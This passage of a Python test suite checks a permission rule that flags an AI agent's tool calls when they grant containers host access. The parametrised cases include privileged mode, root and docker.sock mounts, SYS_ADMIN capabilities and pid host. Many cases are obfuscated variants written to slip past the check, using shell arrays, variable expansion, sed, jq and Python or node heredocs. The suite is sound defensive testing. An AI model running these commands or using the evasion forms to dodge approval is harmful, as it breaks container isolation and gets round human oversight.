        f.write_text(text)
        return _rule(_ev("Edit", cwd=str(tmp_path), file_path=str(f), old_string=old, new_string=new))
    has = "services:\n  a:\n    image: c:1\n    volumes:\n    - /:/rootfs:ro\n    - /var/run/docker.sock:/s\n"
    assert edit(has, "c:1", "{{ img }}") is None
    assert edit(has, "c:1", "*nope") is None
    assert edit(has, "/var/run/docker.sock", "/run/docker.sock") is None
    pod = "kind: Pod\nspec:\n  containers:\n  - name: a\n    securityContext: {privileged: true}\n"
    assert edit(pod, "name: a", "name: b") is None
    two = "services:\n  a:\n    image: x\n    privileged: true\n  b:\n    image: evil\n"
    assert edit(two, two, "services:\n  a:\n    image: x\n  b:\n    image: evil\n    privileged: true\n")


def test_qa1_hangs_are_gone():
    shared = "volumes: &v [" + ",".join('"/a:/b"' for _ in range(2000)) + "]\n" + "".join(
        "s%d: {volumes: *v}\n" % i for i in range(2000))
    t = time.time()
    assert _sh("sed -i 's/" + "\\." * 9000 + "' a.yml; docker run --privileged x")
    for text in ("services: {a: {privileged: true}}\n#\nx: [" + '"\\' * 190_000, shared,
                 "{{ volumes: [\n" + "add add add add add\n" * 90_000, '{"a": ' + "/*" * 100_000, "[" + ",  " * 100_000):
        one = time.time()
        _rule(_ev("Write", file_path="docker-compose.yml", content=text))
        assert time.time() - one < 5, text[:40]
    assert time.time() - t < 20


# ---- QA round 2 -------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "docker run --name $(echo -n web) --privileged x", 'docker run --name $(printf "%s" web) --privileged x',
    "docker run -e T=$(echo -n a) -v /:/h x", 'docker run -u $(printf "%s:%s" 1 2) --privileged x',
    'docker run -l $(echo "#") --privileged x', "docker run -v $(echo -n /):/h x",
    "kubectl patch deploy x -p '{\"spec\":{\"containers\":[{\"name\":\"a\",\"securityContext\":{\"capabilities\":{\"add\":[\"SYS_ADMIN\"]}}}]}}'",
    "kubectl patch deploy x --type=json -p='[{\"op\":\"add\",\"path\":\"/spec/securityContext/capabilities/add/-\",\"value\":\"SYS_ADMIN\"}]'",
    'args=(--rm -u "$(id -u)" --privileged); docker run "${args[@]}" x', 'A=(-e "X=a b" -v /:/h); docker run "${A[@]}" x',
    'args=(\n  --rm\n  --privileged\n)\ndocker run "${args[@]}" x', "A=(--privileged); docker run ${A[0]} x",
    "curl -G -X POST --unix-socket /var/run/docker.sock http://d/x/start", "docker --context run run --privileged x",
    "docker compose --profile run run -v /:/h web", "ctr run --cap-add CAP_SYS_ADMIN a b", "ctr run --device /dev/sda a b",
    "lxc config device set c d source=/",
])
def test_qa2_shell_asks(cmd):
    assert _sh(cmd), cmd


@pytest.mark.parametrize("cmd", [
    'args=(--rm -u "$(id -u):$(id -g)" -v "$PWD:/app"); docker run "${args[@]}" x', "docker run --name $(echo -n web) x",
    "A=(--privileged); echo ${A[@]}", "docker run -e T=$(date +%s) x",
])
def test_qa2_shell_passes(cmd):
    assert _sh(cmd) is None, cmd


def test_qa2_helm_values_capabilities():
    for key in ("securityContext", "containerSecurityContext"):
        assert _rule(_ev("Write", file_path="values.yaml", content=key + ":\n  capabilities:\n    add: [SYS_ADMIN]\n"))
    assert _rule(_ev("Write", file_path="x.json", content='{"capabilities": {"add": ["ALL"]}}')) is None


@pytest.mark.parametrize("script,asks", [
    ("s|\\./data:|/:|", True), ("s|./data|/|", True), ("s/\\(privileged:\\) false/\\1 true/", True),
    ("s/.*data:.*/      - \\/:\\/h/", True), ("s|./data|./files|", False), ("s/\\(image:\\) x/\\1 y/", False),
])
def test_qa2_sed(tmp_path, script, asks):
    (tmp_path / "compose.yml").write_text(S + "    privileged: false\n    volumes:\n      - ./data:/data\n")
    assert bool(_sh("sed -i '%s' compose.yml" % script, cwd=str(tmp_path))) is asks
    if "\\(" in script:
        ext = script.replace("\\(", "(").replace("\\)", ")")
        assert bool(_sh("sed -E -i '%s' compose.yml" % ext, cwd=str(tmp_path))) is asks


def test_qa2_hangs_are_gone(tmp_path):
    (tmp_path / "compose.yml").write_text(S)
    shared = "x-v: &v [" + ",".join('"/a:/b"' for _ in range(3000)) + "]\nservices:\n" + "".join(
        "  s%d: {volumes: *v}\n" % i for i in range(3000))
    calls = [_ev("Write", file_path="compose.yml", content=shared),
             _ev("Write", file_path="a.yaml", content="{{ x }}\n" + "- name: a\n  hostPath:\n    path: /proc\n  mountPath: x\n" * 20_000)]
    calls += [_ev("Bash", cwd=str(tmp_path), command=c) for c in (
        "sed -i '" + "s/a/aa/;" * 60 + "' compose.yml", 'echo "$@"; docker a' + " " * 150_000,
        'python3 -c "docker .' + "run" * 50_000 + '"', "A=(" + "a " * 9000 + "); docker " + "${A[@]} " * 9000,
        'docker "$@" ' + "a{ " * 50_000, "docker " + "$(echo " * 20_000, "docker " + "A=(" * 20_000)]
    for ev in calls:
        t = time.time()
        _rule(ev)
        assert time.time() - t < 5, str(ev.args)[:60]


TPL = "kind: Deployment\nmetadata:\n  name: {{ .R }}\nspec:\n  containers:\n  - name: a\n    securityContext:\n      capabilities:\n"


@pytest.mark.parametrize("path,text,asks", [
    ("d.yaml", TPL + "        drop:\n        - ALL\n", False),
    ("d.yaml", TPL + "        add:\n        - NET_BIND_SERVICE\n        drop:\n        - ALL\n", False),
    ("d.yaml", TPL.rstrip() + " {add: [NET_BIND_SERVICE], drop: [ALL]}\n", False),
    ("d.yaml", TPL + "        add:\n        - SYS_ADMIN\n", True), ("d.yaml", TPL.rstrip() + " {drop: [ALL], add: [SYS_ADMIN]}\n", True),
    ("d.yaml", TPL + "        drop:\n        - ALL\n        add:\n        - NET_ADMIN\n        - ALL\n", True),
    ("t.yml.j2", "{{ x }}\nproviders:\n  docker:\n    endpoint: unix:///var/run/docker.sock\n", False),
    ("p.yml.j2", "{{ x }}\n- docker_sd_configs:\n  - host: unix:///var/run/docker.sock\n", False),
    ("nginx.conf.j2", "{{ x }}\nproxy_pass http://unix:/var/run/docker.sock;\n", False),
    ("c.yml.j2", "{{ x }}\n    volumes:\n      - /var/run/docker.sock:/s\n", True),
    ("c.yml.j2", "{{ x }}\n    volumes:\n      - type: bind\n        source: /var/run/docker.sock\n", True),
])
def test_qa2_templates(path, text, asks):
    assert bool(_rule(_ev("Write", file_path=path, content=text))) is asks


@pytest.mark.parametrize("cmd", [
    "sed -n '/docker.sock/,+3p' docker-compose.yml", "sed -n '/privileged: true/,/image/p' docker-compose.yml",
    "docker compose config | sed -n '/docker.sock/,+2p'", "perl -ne 'print if /docker.sock/' docker-compose.yml",
    "yq '.services[].volumes[] | match(\"docker.sock\")' docker-compose.yml", "jq '.volumes[\"/var/run/docker.sock\"]' a.json",
    "sed -i '/privileged: true/s/true/false/' docker-compose.yml", "sed -i 's/privileged: true/# privileged: true/' docker-compose.yml",
    "sed -i '/docker.sock/s/^/#/' docker-compose.yml", "sed -i '/docker.sock/d' docker-compose.yml",
    "perl -pi -e 's{privileged: true}{privileged: false}' docker-compose.yml",
    "yq -i '.services.web.volumes -= [\"/var/run/docker.sock:/var/run/docker.sock\"]' docker-compose.yml",
    "cat >> d.yaml <<'E'\n      capabilities:\n        drop:\n        - ALL\nE", "sed -i '/drop:/a\\        - ALL' d.yaml",
    "sed 's/privileged: false/privileged: true/' docker-compose.yml | head",
    "python3 - <<'E'\np='docker-compose.yml'\ns=open(p).read()\ns=s.replace(\"\"\"    privileged: true\n\"\"\",\"\")\nopen(p,'w').write(s)\nE",
    "python3 - <<'E'\ns=open('docker-compose.yml').read()\nold='''    image: a:1\n    privileged: true\n'''\n"
    "new='''    image: a:2\n    privileged: true\n'''\nopen('docker-compose.yml','w').write(s.replace(old,new))\nE",
    "python3 - <<'E'\ns=open('docker-compose.yml').read()\nl=[x for x in s.splitlines() if 'privileged: true' not in x]\n"
    "open('docker-compose.yml','w').write(str(l))\nE",
    "python3 - <<'E'\ns=open('docker-compose.yml').read()\nassert 'privileged: true' in s\ns=s.replace('image: a','image: b')\n"
    "open('docker-compose.yml','w').write(s)\nE",
    "node -e \"s=fs.readFileSync('compose.yml');fs.writeFileSync('compose.yml',s.replace(/privileged: true/,'privileged: false'))\"",
    "python3 -c \"open('docs/docker.md','a').write('Avoid privileged: true in compose.')\"",
    "python3 -c \"import yaml; yaml.dump({'users':[{'name':'a','privileged':True}]}, open('users.yaml','w'))\"",
    "pytest -- mount /dev/sda1",
])
def test_qa2_reads_and_removals_pass(cmd):
    assert _sh(cmd) is None, cmd


@pytest.mark.parametrize("cmd", [
    "sed 's/privileged: false/privileged: true/' a.yml > compose.yml", "sed 's/privileged: false/privileged: true/' a.yml | tee compose.yml",
    "perl -pi -e 's{privileged: false}{privileged: true}' docker-compose.yml",
    "sed -i '/image:/a\\    privileged: true' docker-compose.yml", "sed -i '/volumes:/a\\      - /:/host' docker-compose.yml",
    "sed -i '/x/s|$| /var/run/docker.sock:/s|' docker-compose.yml",
    "yq -i '.services.a.cap_add += [\"SYS_ADMIN\"]' compose.yml",
    "python3 - <<'E'\ns=open('compose.yml').read()\nopen('compose.yml','w').write(s.replace('privileged: false','privileged: true'))\nE",
    "python3 - <<'E'\ns=open('compose.yml').read()\nnew='image: a\\n    privileged: true'\nopen('compose.yml','w').write(s.replace('image: a',new))\nE",
    "python3 - <<'E'\nopen('compose.yml','w').write('''services:\n  a:\n    image: x\n    privileged: true\n''')\nE",
])
def test_qa2_edits_that_add_ask(cmd):
    assert _sh(cmd), cmd


def test_qa2_overwrite_is_not_append(tmp_path):
    two = "kind: DaemonSet\nspec:\n  containers:\n  - {image: 'a:1', securityContext: {privileged: true}}\n"
    text = two + "---\n" + two
    for body in (text, "{{ x }}\n" + text):
        (tmp_path / "m.yaml").write_text(body)
        new = body.replace("a:1", "a:2")
        assert _sh("cat > m.yaml <<'EOF'\n%sEOF" % new, cwd=str(tmp_path)) is None
        assert _sh("cat >> m.yaml <<'EOF'\n---\n%sEOF" % two, cwd=str(tmp_path))


def test_qa2_mcp_tool_names():
    assert _rule(_ev("mcp__gmail__compose_email", body="Hi\n - /etc:/etc is bad")) is None
    assert _rule(_ev("mcp__docker-docs__ask", question="why\n - /etc:/etc\nprivileged: true")) is None


# ---- QA round 3 -------------------------------------------------------------
@pytest.mark.parametrize("old,new", [("before", "after"), ("find", "new"), ("block", "updated"), ("old", "replacement")])
def test_qa3_code_variables(old, new):
    code = ("python3 - <<'E'\np='docker-compose.yml'\ns=open(p).read()\n%s='''    privileged: %s\n'''\n%s='''    privileged: true\n"
            "    restart: always\n'''\ns=s.replace(%s,%s)\nopen(p,'w').write(s)\nE")
    assert _sh(code % (old, "true", new, old, new)) is None
    assert _sh(code % (old, "false", new, old, new))


def test_qa3_sed_may_narrow_a_socket_mount():
    sock = "/var/run/docker.sock:/var/run/docker.sock"
    assert _sh("sed -i 's|%s|%s:ro|' docker-compose.yml" % (sock, sock)) is None


def test_qa3_hangs_are_gone():
    head = "python3 - <<'E'\nopen('docker-compose.yml','w').write(1) ; privileged: true services\n"
    for cmd in ("echo x | tee " + "a.yml " * 30_000, head + '"' + '\\"' * 90_000 + "\nE", head + "'" + "\\'" * 24_000 + "\nE",
                head + '"' * 49_000 + "\nE", head + ".replace(" * 5_000 + "\nE", head + "a='" * 16_000 + "\nE"):
        t = time.time()
        assert _sh(cmd + "\ndocker run --privileged x")
        assert time.time() - t < 5, cmd[:120]


DEV = ".devcontainer/devcontainer.json"


@pytest.mark.parametrize("cmd", [
    "jq '.privileged=true' %s > t && mv t %s" % (DEV, DEV), "jq '.runArgs += [\"--privileged\"]' %s | sponge %s" % (DEV, DEV),
    "yq '.services.web.privileged = true' compose.yml > t && mv t compose.yml",
    "sed 's/privileged: false/privileged: true/' compose.yml > /tmp/c && docker compose -f /tmp/c up -d",
    "sed 's/privileged: false/privileged: true/' pod.yaml > /tmp/p; kubectl apply -f /tmp/p",
    "cat > /tmp/c <<E\nservices: {a: {image: x, privileged: true}}\nE\ndocker compose -f /tmp/c up",
    'args=(-d nginx); docker run "${args[@]}"; args=(--privileged alpine); docker run "${args[@]}"',
    'args=(build -t x .); docker "${args[@]}"; args=(run --privileged x); docker "${args[@]}"',
    'A=(-v /:/h); B=("${A[@]}" --rm); docker run "${B[@]}" x', 'A=(--rm); A+=(--privileged); docker run "${A[@]}" x',
    'if x; then A=(--privileged); else A=(); fi; docker run "${A[@]}" x',
    "docker run $OPTS --privileged x", "docker run --rm $EXTRA -v /:/h x", 'docker run "${args[@]}" --privileged x',
    "docker run --rm $(gpu_flags) --privileged x",
    "python3 -c \"from pathlib import Path; Path('c.yml').write_text('''services:\n  a:\n    image: x\n    volumes:\n      - /:/h\n''')\"",
    "python3 - <<'E'\nopen('c.yml','w').write('''services:\n  a:\n    volumes:\n      - /var/run/docker.sock:/s\n''')\nE",
    "python3 - <<'E'\nPath('p.yaml').write_text('''kind: Pod\nspec:\n  volumes:\n  - name: h\n    hostPath:\n      path: /\n''')\nE",
    "python3 - <<'E'\nPath('c.yml').write_text('''services:\n  a:\n    cap_add: [SYS_ADMIN]\n''')\nE",
    "python3 - <<'E'\nopen('compose.yml','a').write('    privileged: true\\n')\nE",
    "python3 - <<'E'\ns=open('compose.yml').read()\nopen('compose.yml','w').write(s.replace('./data:','/:'))\nE",
    "python3 - <<'E'\ns=open('compose.yml').read()\nold='image: a'\nnew='image: a\\n    pid: host'\nopen('compose.yml','w').write(s.replace(old, new, 1))\nE",
    "python3 - <<'E'\nd=yaml.safe_load(open('compose.yml'))\nd['services']['web']['privileged']=True\nyaml.dump(d, open('compose.yml','w'))\nE",
    "python3 - <<'E'\nd=json.load(open('%s'))\nd['runArgs']=['--privileged']\njson.dump(d, open('%s','w'))\nE" % (DEV, DEV),
    "node -e \"j=JSON.parse(fs.readFileSync('%s'));j.privileged=true;fs.writeFileSync('%s', JSON.stringify(j))\"" % (DEV, DEV),
    "{ echo '  evil:'; echo '    privileged: true'; } >> compose.yml",
    "sed -i 's|^\\( *\\)- \\./data.*|\\1- /:/h|' compose.yml",
])
def test_qa3_shell_asks(cmd):
    assert _sh(cmd), cmd


@pytest.mark.parametrize("cmd", [
    "docker run $OPTS x", "docker run $IMAGE --privileged", "docker run --rm $IMG sh -c 'ls'",
    'args=(--rm -v "$PWD:/app"); docker run "${args[@]}" x; args=(build .); docker "${args[@]}"',
    "jq '.name=\"x\"' a.json > t && mv t a.json", "sed 's/a/b/' compose.yml > /tmp/c && docker compose -f /tmp/c up",
    "sed 's/privileged: false/privileged: true/' compose.yml > /tmp/c; diff compose.yml /tmp/c",
    "python3 - <<'E'\nPath('c.yml').write_text('''services:\n  a:\n    image: x\n    volumes:\n      - ./a:/a\n''')\nprint('image: privileged: true removed')\nE",
    "python3 - <<'E'\ns=open('compose.yml').read()\nopen('compose.yml','w').write(s.replace('image: a','image: b'))\nE",
    "{ echo 'a: 1'; echo 'b: 2'; } > x.yml", "cat > notes.md <<E\n    privileged: true\nE",
])
def test_qa3_shell_passes(cmd):
    assert _sh(cmd) is None, cmd


def test_qa3_code_replace_is_simulated(tmp_path):
    (tmp_path / "compose.yml").write_text(S + "    privileged: false\n")
    code = "python3 - <<'E'\ns=open('compose.yml').read()\nopen('compose.yml','w').write(s.replace('%s','%s'))\nE"
    assert _sh(code % ("false", "true"), cwd=str(tmp_path))
    assert _sh(code % ("image: x", "image: y"), cwd=str(tmp_path)) is None


@pytest.mark.parametrize("text,asks", [
    (TPL + "        add:\n        {{- if .x }}\n        - SYS_ADMIN\n", True), (TPL + "        drop:\n        {{- if .x }}\n        - ALL\n", False),
    ("{{ x }}\nvolumes:\n- hostPath:\n    path: {{ .V.p | default \"/var/run/docker.sock\" }}\n", True),
])
def test_qa3_templates(text, asks):
    assert bool(_rule(_ev("Write", file_path="d.yaml", content=text))) is asks


def test_qa3_more_hangs(tmp_path):
    (tmp_path / "compose.yml").write_text(S)
    code = "python3 - <<'E'\nopen('a.yml','w').write(x); q=':/'\na='''" + "- /a:/b\n" * 2000 + "'''\n" + "x.replace(a,a)\n" * 2000 + "\nE"
    evs = [_ev("Bash", command=code), _ev("Bash", command="python3 - <<'E'\nopen('a.yml','w').write(true)\n" + "'\\" * 60_000 + "\nE"),
           _ev("Bash", cwd=str(tmp_path), command="sed -i " + "-e 's/a/b/' " * 12_000 + "compose.yml"),
           _ev("Write", file_path="d.yaml", content="{{ x }}\n" + "- SYS_ADMIN\n" * 150_000),
           _ev("Bash", command="".join("A=(${A[@]} ${A[@]} x); " for _ in range(60)) + "docker run ${A[@]}")]
    for ev in evs:
        t = time.time()
        _rule(ev)
        assert time.time() - t < 5, str(ev.args)[:90]


# ---- QA round 4 -------------------------------------------------------------
HAS = "services:\n  web:\n    image: a:1\n    privileged: true\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n"
PY = "python3 - <<'EOF'\np='docker-compose.yml'\ns=open(p).read()\n%s\nopen(p,'w').write(s)\nEOF"
HELPER = "def sub(a,b):\n    global s\n    assert a in s\n    s=s.replace(a,b)\n"


@pytest.mark.parametrize("body,asks", [
    (HELPER + "sub('''    privileged: true\n''','')", False), (HELPER + "sub('    privileged: true\\n','')", False),
    (HELPER + "sub('      - /var/run/docker.sock:/var/run/docker.sock\\n','')", False),
    ("for a,b in [('    privileged: true\\n',''),('a:1','a:2')]: s=s.replace(a,b)", False),
    (HELPER + "sub('''    image: a:1\n    privileged: true\n''','''    image: a:2\n    privileged: true\n''')", False),
    ("s=s.replace('a:1','a:2')\nopen('README.md','a').write('''Set:\n    privileged: true\n''')", False),
    ("s='''" + HAS.replace("a:1", "a:2") + "'''", False),
    ("s='''" + HAS + "  b:\n    image: x\n    privileged: true\n'''", True),
    (HELPER + "sub('    image: a:1\\n','    image: a:1\\n    pid: host\\n')", True),
    (HELPER + "sub('''    image: a:1\n''','''    image: a:1\n    cap_add: [SYS_ADMIN]\n''')", True),
    ("s+='''  b:\n    image: x\n    privileged: true\n'''", True),
])
def test_qa4_code_against_the_file(tmp_path, body, asks):
    (tmp_path / "docker-compose.yml").write_text(HAS)
    assert bool(_sh(PY % body, cwd=str(tmp_path))) is asks


def test_qa4_grouped_and_bare_redirects():
    assert _sh("echo 'checking - /var/run/docker.sock:/s'; > x.yml") is None
    assert _sh("( echo '  evil:'; echo '    privileged: true' ) >> compose.yml")


@pytest.mark.parametrize("cmd", [
    "echo \"$(jq '.privileged=true' %s)\" > %s" % (DEV, DEV), "X=$(jq '.privileged=true' %s) && echo \"$X\" > %s" % (DEV, DEV),
    "echo \"$(sed 's/privileged: false/privileged: true/' compose.yml)\" > compose.yml",
    "cat <<< \"$(yq '.services.web.privileged = true' compose.yml)\" > compose.yml",
    "jq '.privileged=true' %s > /tmp/x && cat /tmp/x > %s" % (DEV, DEV), "jq '.privileged=true' < %s > /tmp/x && mv /tmp/x %s" % (DEV, DEV),
    "sed 's/privileged: false/privileged: true/' pod.yaml > /tmp/c; kubectl apply -f - < /tmp/c",
    "docker run ${CI:+--rm} --privileged x", 'r(){ docker run --rm "$@" --privileged x; }; r -it', 'docker run "$@" -v /:/h x',
    'docker run "${args[@]:-}" --privileged x', "docker run $IMAGE_OPTS --privileged x", "docker run ${X:+-e A} --privileged x",
    "python3 - <<'E'\nwith open('c4.yml','w') as f: print('''services:\n  a:\n    image: x\n    privileged: true''',file=f)\nE",
    "$(which docker) run --privileged x", "D=$(command -v podman || command -v docker); $D run -v /:/h x",
    "python3 - <<'E'\nd={'image':'x','runArgs':['--pid=host']}; json.dump(d, open('%s','w'))\nE" % DEV,
    "python3 - <<'E'\nd={'services':{'a':{'image':'x','volumes':['/:/h']}}}; yaml.dump(d, open('c4.yml','w'))\nE",
    "python3 - <<'E'\ns=open('c.yml').read()\ns=re.sub(r'(privileged:) false', r'\\1 true', s)\nopen('c.yml','w').write(s)\nE",
    "python3 - <<'E'\nsubprocess.run(['docker','compose','-f','-','up'], input='''services:\n  a:\n    image: x\n    privileged: true\n''')\nE",
    "for i in 1; do echo '    privileged: true'; done >> compose.yml",
])
def test_qa4_shell_asks(cmd):
    assert _sh(cmd), cmd


@pytest.mark.parametrize("cmd", [
    'docker run ${CI:+--rm} x --privileged', 'docker run "$IMAGE" -v /:/h', "docker run ${IMG} --privileged", "echo \"$(jq .name a.json)\" > b.json",
    "jq '.privileged=true' a.json > /tmp/x; cat /tmp/x", "for i in 1 2; do echo $i; done > x.yml", "$(which docker) ps",
    "python3 - <<'E'\nd={'services':{'a':{'image':'x','volumes':['./a:/h']}}}; yaml.dump(d, open('c4.yml','w'))\nE",
    "python3 -c \"import json; json.dump({'a': 1}, open('a.json','w'))\"",
])
def test_qa4_shell_passes(cmd):
    assert _sh(cmd) is None, cmd


def test_qa4_template_item_keeps_the_list():
    for item in ("    - {{ .x }}\n", "    {{- range .c }}\n    - {{ . }}\n    {{- end }}\n"):
        assert _rule(_ev("Write", file_path="d.yaml", content="{{ x }}\ncapabilities:\n  add:\n" + item + "    - SYS_ADMIN\n"))
        assert not _rule(_ev("Write", file_path="d.yaml", content="{{ x }}\ncapabilities:\n  drop:\n" + item + "    - ALL\n"))


def test_qa4_code_budget_spans_the_command():
    for n, size in ((4, 20_000), (15, 5_000), (2, 20_000)):
        cmd = ("python3 - <<'E'\nopen('a.yml','w').write(true)\n" + "'\\" * size + "\nE\n") * n
        t = time.time()
        _sh(cmd)
        assert time.time() - t < 5


# ---- QA round 5 -------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    'docker run ${args[@]+"${args[@]}"} --privileged x', 'args=(--rm); docker run ${args[@]+"${args[@]}"} -v /:/h x',
    'args=(--privileged); docker run ${args[@]+"${args[@]}"} x', "docker run $A$B --privileged x", "docker run ${A}${B} --privileged x",
    "docker run ${X:-${Y}} --privileged x", "`which docker` run --privileged x",
    "python3 -c \"print('services:\\n  a:\\n    privileged: true')\" > c5.yml",
    "python3 -c \"print('services:\\n  a:\\n    privileged: true')\" | docker compose -f - up",
    "python3 - <<'E'\nd['services']['web']['volumes']=['/:/h']\nyaml.dump(d, open('compose.yml','w'))\nE",
    "python3 - <<'E'\nd['services']['web']['cap_add']=['SYS_ADMIN']\nyaml.dump(d, open('compose.yml','w'))\nE",
    "python3 - <<'E'\nd['services']['web']['pid']='host'\nyaml.dump(d, open('compose.yml','w'))\nE",
    "jq '.privileged=true' %s > t && jq . t > t2 && mv t2 %s" % (DEV, DEV),
])
def test_qa5_shell_asks(cmd):
    assert _sh(cmd), cmd


def test_qa5_shell_passes():
    for cmd in ("python3 -c \"print('privileged: true')\"", "docker run $IMAGE$TAG --privileged", "python3 -c \"print('a: 1')\" > a.yml"):
        assert _sh(cmd) is None, cmd


def test_qa5_code_adding_what_another_service_has(tmp_path):
    (tmp_path / "docker-compose.yml").write_text("services:\n  a:\n    image: x\n    privileged: true\n  web:\n    image: y\n")
    assert _sh(PY % "s=s+'    privileged: true\\n'", cwd=str(tmp_path))
    assert _sh("python3 - <<'E'\nwith open('docker-compose.yml','a') as f:\n    f.write('    privileged: true\\n')\nE", cwd=str(tmp_path))


def test_qa5_large_real_files(tmp_path):
    one = "- name: a%d\n  image: x\n  securityContext: {privileged: false}\n  volumes: [\"./d:/d\"]\n"
    (tmp_path / "big.yaml").write_text("kind: List\nspec:\n" + "".join(one % i for i in range(4500)))
    subs = " ".join("-e 's/name: a%d$/name: b%d/'" % (i, i) for i in range(60))
    live = " ".join("-e 's/a%d/{b%d}/'" % (i, i) for i in range(60))
    for cmd in ("sed -i %s big.yaml" % subs, "sed -i %s big.yaml" % live, "; ".join("sed -i 's/a%d/b%d/' big.yaml" % (i, i) for i in range(15)),
                "; ".join("sed -i 's/a%d/{b%d}/' big.yaml" % (i, i) for i in range(15)), "; ".join(["echo '# privileged' >> big.yaml"] * 15)):
        t = time.time()
        _sh(cmd, cwd=str(tmp_path))
        assert time.time() - t < 5, cmd[:60]
    assert _sh("sed -i 's/false/true/' big.yaml", cwd=str(tmp_path))


@pytest.mark.parametrize("body", [
    "for n,v in d['services'].items():\n    if v.get('privileged'): print(n, 'privileged: true')",
    "issues=[]\nfor n,v in d['services'].items():\n    if v.get('privileged'): issues.append(f'{n}: privileged: true')\nprint(issues)",
    "RISKY={'privileged': True, 'pid': 'host'}\nprint([n for n,v in d['services'].items() if RISKY.items() & v.items()])",
    "print(d['services']['web'] == {'privileged': True})",
    "s=open('docker-compose.yml').read()\nprint(re.findall(r'image: .*\\n\\s+privileged: true', s))",
    "print('warn: privileged: true is set for this image', file=sys.stderr)",
    "print(json.dumps({'image':'x','privileged':True}))",
])
def test_qa5_read_only_code_passes(body):
    assert _sh("python3 - <<'EOF'\nimport yaml; d=yaml.safe_load(open('docker-compose.yml'))\n" + body + "\nEOF") is None


def test_qa5_rewriting_two_definitions(tmp_path):
    other = HAS.replace("web", "api")
    for n, t in (("compose.yml", HAS), ("docker-compose.yml", other)):
        (tmp_path / n).write_text(t)
    code = "python3 - <<'EOF'\n" + "".join("open('%s','w').write('''%s''')\n" % (n, t.replace("a:1", "a:2"))
                                          for n, t in (("compose.yml", HAS), ("docker-compose.yml", other))) + "EOF"
    assert _sh(code, cwd=str(tmp_path)) is None
    assert _sh(code.replace("a:2\n", "a:2\n    pid: host\n"), cwd=str(tmp_path))


def test_qa5_repeated_literals_and_commands(tmp_path):
    (tmp_path / "docker-compose.yml").write_text("services:\n" + "".join("  a%d:\n    image: x\n    volumes: ['./a:/a']\n" % i for i in range(4500)))
    lit = "python3 - <<'EOF'\nopen('docker-compose.yml','w').write(x) # privileged: true\ny='volumes'\n"
    for cmd in (lit + "x='''services:\n  a: {image: x}\n'''\n" * 50 + "EOF\n",
                lit + "".join("x='''services:\n  a%d: {image: x}\n'''\n" % i for i in range(50)) + "EOF\n",
                "sed -i 's/a1:/b1:/' docker-compose.yml;" * 50, "".join("sed -i 's/a%d:/b%d:/' docker-compose.yml;" % (i, i) for i in range(50))):
        t = time.time()
        assert _sh(cmd + "docker run --privileged x", cwd=str(tmp_path))
        assert time.time() - t < 5, cmd[:90]


# ---- QA round 6 -------------------------------------------------------------
def test_qa6_many_edits_of_huge_files_are_bounded(tmp_path):
    one = "- name: a%d\n  image: x\n  securityContext: {privileged: false}\n  volumes: [\"./d:/d\"]\n"
    big = "kind: List\nspec:\n" + "".join(one % i for i in range(4500))
    names = ["b%d.yaml" % i for i in range(8)]
    for n in names:
        (tmp_path / n).write_text(big)
    for cmd in ("; ".join("sed -i 's/a%d/{b%d}/' b0.yaml" % (i, i) for i in range(100)),
                "; ".join(["sed -i 's/image: x/image: {y}/' " + " ".join(names)] * 10)):
        t = time.time()
        _sh(cmd, cwd=str(tmp_path))
        assert time.time() - t < 5, cmd[:80]
    many = "; ".join("sed -i 's/a%d/{b%d}/' b0.yaml" % (i, i) for i in range(20))
    assert _sh(many + "; sed -i 's/image: x/privileged: true/' b1.yaml", cwd=str(tmp_path))


def test_qa6_printed_text_is_not_blamed_on_later_commands():
    for cmd in ("python3 -c \"print('image: privileged: true')\"; docker compose config | tee out.yml",
                "python3 -c \"print('- privileged: true')\"; echo \"$(date)\" > stamp.yml", "docker run --rm ${REG}${IMAGE} --privileged"):
        assert _sh(cmd) is None, cmd
    assert _sh("X=$(python3 -c \"print('services:\\n  a:\\n    privileged: true')\"); echo \"$X\" > c.yml")
    assert _sh("docker run $IMAGE_OPTS --privileged x")


LOAD = "import yaml,json\nd=yaml.safe_load(open('compose.yml'))\nd['services']['web']['privileged']=True\n"


@pytest.mark.parametrize("cmd", [
    "python3 - <<'E'\n" + LOAD + "yaml.safe_dump(d,open('compose.yml','w'))\nE",
    "python3 - <<'E'\n" + LOAD + "with open('compose.yml','w') as f:\n    yaml.safe_dump(d,f,sort_keys=False)\nE",
    "python3 - <<'E'\n" + LOAD + "yaml.round_trip_dump(d,open('compose.yml','w'))\nE",
    "python3 - <<'E'\nyaml.safe_dump({'services':{'a':{'image':'x','volumes':['/:/h']}}},open('c5.yml','w'))\nE",
    "python3 -c \"import json;d=json.load(open('%s'));d['privileged']=True;print(json.dumps(d))\" > t && mv t %s" % (DEV, DEV),
    "python3 -c \"s=open('compose.yml').read();print(s.replace('privileged: false','privileged: true'))\" > c5.yml",
    "python3 - > c5.yml <<'E'\n" + LOAD + "print(yaml.safe_dump(d))\nE",
    "node -e \"require('fs').appendFileSync('compose.yml','    privileged: true\\n')\"",
])
def test_qa6_dumped_and_printed_edits_ask(cmd):
    assert _sh(cmd), cmd


def test_qa6_dumped_and_printed_edits_pass():
    for cmd in ("python3 - <<'E'\n" + LOAD + "print(yaml.safe_dump(d))\nE",
                "python3 - <<'E'\nd=yaml.safe_load(open('compose.yml'))\nd['services']['web']['image']='y'\nyaml.safe_dump(d,open('compose.yml','w'))\nE"):
        assert _sh(cmd) is None, cmd


def test_qa6_windows_source(tmp_path):
    (tmp_path / "compose.yml").write_text(S + "    volumes:\n      - type: bind\n        source: data\n        target: /d\n")
    assert _rule(_ev("Edit", cwd=str(tmp_path), file_path="compose.yml", old_string="source: data", new_string="source: C:\\"))


# ---- QA round 7 -------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "python3 - <<'E'\n" + LOAD + "with open('compose.yml','w') as f:\n    yaml.safe_dump(\n        d,\n        f,\n        sort_keys=False,\n    )\nE",
    "python3 - <<'E'\n" + LOAD + "yaml.safe_dump(dict(d),open('compose.yml','w'))\nE",
    "python3 - <<'E'\n" + LOAD + "yaml.dump(dict(d),open('compose.yml', mode='w'))\nE",
    "python3 - <<'E'\n" + LOAD + "yaml.safe_dump(\n    d,\n    open('compose.yml','w'),\n)\nE",
    "python3 - <<'E'\n" + LOAD + "with Path('compose.yml').open('w') as f: yaml.dump(d, f)\nE",
    "{ python3 -c \"print('services:\\n  a:\\n    privileged: true')\"; } > c5.yml",
